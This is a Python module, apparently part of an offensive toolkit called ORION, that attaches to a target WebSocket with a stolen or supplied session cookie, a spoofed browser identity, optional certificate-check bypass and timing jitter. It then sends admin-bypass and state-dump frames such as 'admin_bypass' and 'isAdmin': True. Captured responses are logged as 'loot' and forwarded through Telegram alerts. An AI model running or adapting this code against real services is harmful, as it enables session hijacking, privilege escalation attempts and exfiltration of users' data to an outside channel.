#!/usr/bin/env python3
"""
WEBSOCKET_HIJACKER.PY v1.1 — WebSocket & Real-Time Event Stream Auditor
"""
import asyncio
import concurrent.futures
import hashlib
import inspect
import json
import ssl
import sys
from typing import Any
from urllib.parse import urlsplit, urlunsplit

try:
    import websockets
except ImportError:
    websockets = None  # type: ignore[assignment]

try:
    from modules.behavioral_mimic import apply_behavioral_jitter, get_randomized_hints
except ImportError:
    def apply_behavioral_jitter() -> None:
        return None

    def get_randomized_hints() -> dict[str, str]:
        return {}

try:
    from modules.loot_logger import save_session_loot
except ImportError:
    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

try:
    from modules.telegram_notifier import send_telegram_alert
except ImportError:
    async def send_telegram_alert(*args: Any, **kwargs: Any) -> None:
        return None

try:
    from modules.telemetry import stream_proof
except ImportError:
    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None

COLORS = {
    "RED": "\033[91m",
    "GREEN": "\033[92m",
    "YELLOW": "\033[93m",
    "BLUE": "\033[94m",
    "CYAN": "\033[96m",
    "MAGENTA": "\033[95m",
    "RESET": "\033[0m",
    "BOLD": "\033[1m",
}

FORBIDDEN_WS_HEADERS = {"host", "content-length", "upgrade", "connection"}

_background_tasks: set[asyncio.Task] = set()


def terminal(message: str) -> None:
    sys.stdout.write(message + "\n")
    sys.stdout.flush()


def _sanitize_ws_headers(headers: dict[str, Any] | None) -> dict[str, str]:
    if not isinstance(headers, dict):
        return {}
    cleaned: dict[str, str] = {}
    for k, v in headers.items():
        if k is None or v is None:
            continue
        key = str(k).strip()
        if not key or key.lower() in FORBIDDEN_WS_HEADERS:
            continue
        cleaned[key] = str(v)
    return cleaned


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


def normalize_ws_uri(raw_url: str) -> str:
    cleaned = (raw_url or "").strip()
    if not cleaned:
        raise ValueError("WebSocket target URL is empty.")
    if "://" not in cleaned:
        cleaned = "wss://" + cleaned
    parsed = urlsplit(cleaned)
    scheme = (parsed.scheme or "wss").lower()
    if scheme in ("https", "wss"):
        ws_scheme = "wss"
    elif scheme in ("http", "ws"):
        ws_scheme = "ws"
    else:
        raise ValueError(f"{raw_url} isn't a valid URI: scheme isn't ws or wss")
    if not parsed.hostname:
        raise ValueError(f"Invalid WebSocket hostname in {raw_url}")
    return urlunsplit((ws_scheme, parsed.netloc, parsed.path or "/ws", parsed.query, parsed.fragment))


async def broadcast_tg_alert_async(loot_type: str, details: Any) -> None:
    try:
        await asyncio.wait_for(send_telegram_alert(loot_type, details), timeout=8)
    except Exception:
        pass


def broadcast_tg_alert_sync(loot_type: str, details: Any) -> None:
    """Non-blockingly fires Telegram alerts from WebSocket functions."""
    try:
        loop = asyncio.get_running_loop()
        if not loop.is_closed():
            task = loop.create_task(broadcast_tg_alert_async(loot_type, details))
            _background_tasks.add(task)
            task.add_done_callback(_background_tasks.discard)
    except RuntimeError:
        try:
            asyncio.run(broadcast_tg_alert_async(loot_type, details))
        except Exception:
            pass


def _connect_ws(ws_uri: str, headers: dict[str, str], *, verify_ssl: bool = True):
    if websockets is None:
        raise RuntimeError("missing_dependency:websockets")

    ssl_ctx = None
    if ws_uri.startswith("wss://"):
        ssl_ctx = ssl.create_default_context()
        if not verify_ssl:
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE

    sig = inspect.signature(websockets.connect)
    kwargs: dict[str, Any] = {"open_timeout": 5.0, "close_timeout": 2.0}
    if ssl_ctx is not None:
        kwargs["ssl"] = ssl_ctx

    if "additional_headers" in sig.parameters:
        kwargs["additional_headers"] = headers
    elif "extra_headers" in sig.parameters:
        kwargs["extra_headers"] = headers

    return websockets.connect(ws_uri, **kwargs)


async def audit_websocket_with_meta(
    target_ws_url: str,
    auth_cookie: str | None = None,
    custom_payloads: list[str] | None = None,
    *,
    verify_ssl: bool = True,
) -> dict[str, Any]:
    if websockets is None:
        return {
            "status": "skipped",
            "reason": "missing_dependency:websockets",
            "retryable": False,
            "frames": [],
        }

    try:
        ws_uri = normalize_ws_uri(target_ws_url)
    except ValueError as exc:
        terminal(f"{COLORS['RED']}[-] WebSocket URI error: {exc}{COLORS['RESET']}")
        return {
            "status": "error",
            "error": str(exc),
            "frames": [],
        }

    terminal(
        f"\n{COLORS['MAGENTA']}[***] INITIALIZING WEBSOCKET STREAM AUDIT [{ws_uri}] [***]{COLORS['RESET']}"
    )
    apply_behavioral_jitter()

    headers: dict[str, str] = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
        "Pragma": "no-cache",
        "Cache-Control": "no-cache",
    }
    headers.update(_sanitize_ws_headers(get_randomized_hints()))
    if auth_cookie:
        headers["Cookie"] = auth_cookie

    payloads = custom_payloads or [
        json.dumps({"action": "subscribe", "channel": "order_book"}),
        json.dumps({"action": "get_balance"}),
        json.dumps({"token": "admin", "role": "superuser", "isAdmin": True}),
        json.dumps({"method": "admin_bypass", "auth": True}),
        json.dumps({"event": "auth", "data": {"token": "bypass_token_99"}}),
        json.dumps({"cmd": "dump_state"}),
    ]

    captured_loot: list[dict[str, Any]] = []
    seen_hashes: set[str] = set()
    timeouts = 0

    try:
        terminal(f"{COLORS['CYAN']}[*] Establishing WebSocket connection to {ws_uri}...{COLORS['RESET']}")
        async with _connect_ws(ws_uri, headers, verify_ssl=verify_ssl) as websocket:
            for payload in payloads:
                terminal(f"{COLORS['BLUE']}[*] Sending WebSocket frame payload: {payload}{COLORS['RESET']}")
                await websocket.send(payload)
                try:
                    response = await asyncio.wait_for(websocket.recv(), timeout=2.5)
                    if response and len(str(response).strip()) > 0:
                        resp_text = (
                            response.decode("utf-8", errors="replace")
                            if isinstance(response, bytes)
                            else str(response)
                        )
                        loot_hash = hashlib.sha256(resp_text.encode("utf-8", errors="ignore")).hexdigest()
                        if loot_hash in seen_hashes:
                            continue
                        seen_hashes.add(loot_hash)

                        terminal(f"{COLORS['RED']}{COLORS['BOLD']}[!] WEBSOCKET FRAME CAPTURE{COLORS['RESET']}")
                        terminal(f"  └── Received: {resp_text[:300]}{COLORS['GREEN']}")

                        frame_entry = {
                            "sent": payload,
                            "received": resp_text[:4096],
                            "integrity_hash": loot_hash,
                        }
                        captured_loot.append(frame_entry)
                        await _maybe_await(
                            stream_proof(
                                "WS_FRAME_CAPTURE",
                                ws_uri,
                                {"payload": payload},
                                resp_text[:200],
                                frame_entry,
                            )
                        )
                except asyncio.TimeoutError:
                    timeouts += 1
                    terminal(f"{COLORS['YELLOW']}(Frame transmission timed out awaiting server response){COLORS['RESET']}")

        if captured_loot:
            terminal(f"{COLORS['GREEN']}[+] WebSocket audit complete. Captured {len(captured_loot)} unique frames.{COLORS['RESET']}")
            loot_hash_summary = hashlib.sha256(
                json.dumps(captured_loot, sort_keys=True).encode("utf-8", errors="ignore")
            ).hexdigest()
            loot_payload = {
                "target": ws_uri,
                "loot_count": len(captured_loot),
                "integrity_hash": loot_hash_summary,
                "frames": captured_loot[:5],
            }
            await _maybe_await(
                save_session_loot(
                    target=ws_uri,
                    endpoint="websocket_stream",
                    finding_type="WEBSOCKET_AUDIT_CAPTURE",
                    status=200,
                    headers={},
                    body=json.dumps(captured_loot[:10]),
                    extra_loot=loot_payload,
                )
            )
            broadcast_tg_alert_sync("WebSocket Stream Audit", loot_payload)
        else:
            terminal(f"{COLORS['YELLOW']}[-] Connected to WebSocket but no actionable frames captured.{COLORS['RESET']}")

        return {
            "status": "completed",
            "ws_uri": ws_uri,
            "timeouts": timeouts,
            "frames": captured_loot,
        }

    except Exception as exc:
        err_msg = f"{type(exc).__name__}: {exc}"
        terminal(f"{COLORS['RED']}[-] WebSocket connection/audit error: {err_msg}{COLORS['RESET']}")
        return {
            "status": "error",
            "ws_uri": ws_uri,
            "error": err_msg,
            "timeouts": timeouts,
            "frames": captured_loot,
        }


async def audit_websocket(
    target_ws_url: str,
    auth_cookie: str | None = None,
    custom_payloads: list[str] | None = None,
    *,
    verify_ssl: bool = True,
) -> list[dict[str, Any]]:
    meta = await audit_websocket_with_meta(
        target_ws_url,
        auth_cookie=auth_cookie,
        custom_payloads=custom_payloads,
        verify_ssl=verify_ssl,
    )
    return list(meta.get("frames") or [])


async def run_websocket_audit(
    target_ws_url: str,
    auth_cookie: str | None = None,
    custom_payloads: list[str] | None = None,
    *,
    verify_ssl: bool = True,
) -> list[dict[str, Any]]:
    """Compatibility wrapper for CognitiveOperator."""
    return await audit_websocket(
        target_ws_url,
        auth_cookie=auth_cookie,
        custom_payloads=custom_payloads,
        verify_ssl=verify_ssl,
    )


def _run_coro_sync(coro):
    try:
        loop = asyncio.get_running_loop()
    except RuntimeError:
        loop = None

    if loop and loop.is_running():
        with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
            return pool.submit(asyncio.run, coro).result()
    return asyncio.run(coro)


def _extract_cookie_header(payload: dict[str, Any]) -> str | None:
    direct = payload.get("auth_cookie") or payload.get("cookie")
    if isinstance(direct, str) and direct.strip():
        return direct.strip()
    shared = payload.get("shared_context")
    if isinstance(shared, dict):
        cookies = shared.get("cookies")
        if isinstance(cookies, dict) and cookies:
            return "; ".join(f"{k}={v}" for k, v in cookies.items())
    return None


def run(input_data: dict[str, Any]) -> dict[str, Any]:
    """ORION worker entry point for websocket_hijacker."""
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("ws_url")
        or payload.get("target_ws_url")
        or payload.get("url")
        or ""
    ).strip()

    if not target:
        return {
            "status": "skipped",
            "module": "websocket_hijacker",
            "reason": "No 'target', 'ws_url', or 'url' provided in input_data.",
        }

    if websockets is None:
        return {
            "status": "skipped",
            "module": "websocket_hijacker",
            "target": target,
            "reason": "missing_dependency:websockets",
            "retryable": False,
        }

    auth_cookie = _extract_cookie_header(payload)
    verify_ssl = bool(payload.get("verify_ssl", payload.get("verify_tls", True)))
    custom_payloads = payload.get("payloads") or payload.get("custom_payloads")
    if isinstance(custom_payloads, list):
        custom_payloads = [
            item if isinstance(item, str) else json.dumps(item) for item in custom_payloads
        ]
    else:
        custom_payloads = None

    meta = _run_coro_sync(
        audit_websocket_with_meta(
            target,
            auth_cookie=auth_cookie,
            custom_payloads=custom_payloads,
            verify_ssl=verify_ssl,
        )
    )
    captured = list(meta.get("frames") or [])
    result: dict[str, Any] = {
        "status": meta.get("status", "completed"),
        "module": "websocket_hijacker",
        "target": target,
        "ws_uri": meta.get("ws_uri", target),
        "timeouts": meta.get("timeouts", 0),
        "captured_count": len(captured),
        "frames": captured,
    }
    if meta.get("error"):
        result["error"] = meta["error"]
    return result


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "wss://example.invalid/ws"
    asyncio.run(audit_websocket(target))
